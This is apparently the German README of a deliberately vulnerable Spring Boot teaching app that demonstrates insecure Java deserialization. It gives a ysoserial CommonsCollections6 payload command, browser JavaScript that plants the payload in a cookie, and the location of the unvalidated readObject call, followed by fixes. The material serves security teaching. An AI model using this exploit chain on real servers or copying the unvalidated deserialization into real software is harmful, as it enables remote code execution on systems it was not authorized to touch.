# 🍪 TapTheCookie

Ein simples Idle/Clicker-Game mit Spring Boot, das eine **absichtlich eingebaute
Insecure-Deserialization-Schwachstelle (OWASP A08:2021)** demonstriert.

> ⚠️ **Nur für Lehr- und Demo-Zwecke (Secure Software Engineering).**
> Niemals auf einem echten Server deployen. Nur lokal ausführen.

## Tech-Stack
- Java 17, Spring Boot 3.2.1
- Spring Data JPA + H2 (In-Memory)
- Thymeleaf + Vanilla JS + CSS
- Maven
- `commons-collections:3.2.1` (**absichtlich** alte, verwundbare Version für die ysoserial-Gadget-Chain)

## Starten
```bash
mvn spring-boot:run
# oder
mvn clean package -DskipTests && java -jar target/tapthecookie-1.0.0.jar
```
App läuft auf <http://localhost:8080>.
H2-Console: <http://localhost:8080/h2-console> (JDBC URL: `jdbc:h2:mem:tapthecookie`)

## Demo-Flow
1. Registrieren unter `/register`
2. Einloggen → Spiel startet, Cookie klicken, Upgrades kaufen
3. DevTools öffnen (`F12 → Console`)
4. Präparierten Payload als Cookie setzen:
   ```javascript
   document.cookie = "bytestream=<BASE64_PAYLOAD>; path=/";
   fetch("/admin/session").then(r => r.text()).then(console.log);
   ```
5. Payload erzeugen (Präsentation):
   ```bash
   java -jar ysoserial.jar CommonsCollections6 "calc.exe" | base64 -w 0
   ```
6. Server deserialisiert → Code wird ausgeführt → **RCE demonstriert**

## Wo ist die Schwachstelle?
`controller/AdminController.java`, Methode `deserializeSession()`:
`ObjectInputStream.readObject()` wird **ohne jede Validierung** auf base64-dekodierte
Cookie-Bytes angewendet.

## Der Fix (siehe Präsentation)
1. `ObjectInputStream` mit `resolveClass()`-Whitelist (nur `com.demo.tapthecookie.*`)
2. Keine rohe Java-Serialisierung für Cookies → signierte JWTs / serverseitige Session-IDs
3. `commons-collections` auf `>= 3.2.2` aktualisieren

## Begriffe
- **Serialisierung**: Ein Objekt wird in einen Byte-Stream umgewandelt (übertragbar/speicherbar).
- **Deserialisierung**: Aus dem Byte-Stream wird wieder ein Objekt im Speicher erzeugt.
- **Insecure Deserialization**: Die App deserialisiert nicht vertrauenswürdige Daten ohne
  Validierung — ein Angreifer kann Gadget-Chains einschleusen und Code ausführen (RCE).
